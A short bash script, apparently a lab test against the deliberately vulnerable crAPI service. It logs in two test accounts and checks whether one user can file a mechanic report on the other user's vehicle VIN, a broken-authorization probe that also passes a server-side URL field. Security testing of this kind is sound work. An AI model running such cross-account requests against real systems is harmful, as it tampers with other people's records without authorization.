#!/usr/bin/env bash
# Minimal feasibility probe (2 lab requests, not a dataset): own-VIN vs foreign-VIN report creation.
set -uo pipefail
cd "$(dirname "${BASH_SOURCE[0]}")/../.."
source tests/lib/crapi_common.sh
crapi_preflight
declare -a TLS; mapfile -t TLS < <(crapi_curl_tls_opts)
J1=$(crapi_login victim01 'Test1234!'); J2=$(crapi_login victim02 'Test1234!')
trap 'rm -f "$J1" "$J2" /tmp/ewp.body' EXIT
api=http://crapi-workshop.crapi.svc.cluster.local:8000/workshop/api/mechanic/receive_report
vin_of() { curl -s -A "$BROWSER_UA" "${TLS[@]}" -b "$1" --max-time 25 "$BFF_URL/identity/api/v2/vehicle/vehicles" | grep -oE '"vin":"[^"]+"' | head -1 | cut -d'"' -f4; }
code_of() { curl -s -A "$BROWSER_UA" "${TLS[@]}" -b "$1" --max-time 25 "$BFF_URL/workshop/api/mechanic/" | grep -oE '"mechanic_code":"[^"]+"' | head -1 | cut -d'"' -f4; }
V1=$(vin_of "$J1"); V2=$(vin_of "$J2"); MC=$(code_of "$J2")
echo "victim01 vin=$V1  victim02 vin=$V2  mechanic=$MC"
echo "T0=$(date -u +%s)"
create() { curl -s -o /tmp/ewp.body -w '%{http_code}' -A "$BROWSER_UA" "${TLS[@]}" -b "$1" -H 'Content-Type: application/json' --max-time 40 \
  -d "{\"mechanic_code\":\"$MC\",\"vin\":\"$2\",\"problem_details\":\"probe $3\",\"mechanic_api\":\"$api\",\"repeat_request_if_failed\":false,\"number_of_repeats\":1}" \
  "$BFF_URL/workshop/api/merchant/contact_mechanic"; }
echo "OWN     (victim02 creates for own vin)   : $(create "$J2" "$V2" own-$(date +%s))  $(head -c 160 /tmp/ewp.body)"
echo "FOREIGN (victim02 creates for victim01)  : $(create "$J2" "$V1" foreign-$(date +%s))  $(head -c 160 /tmp/ewp.body)"
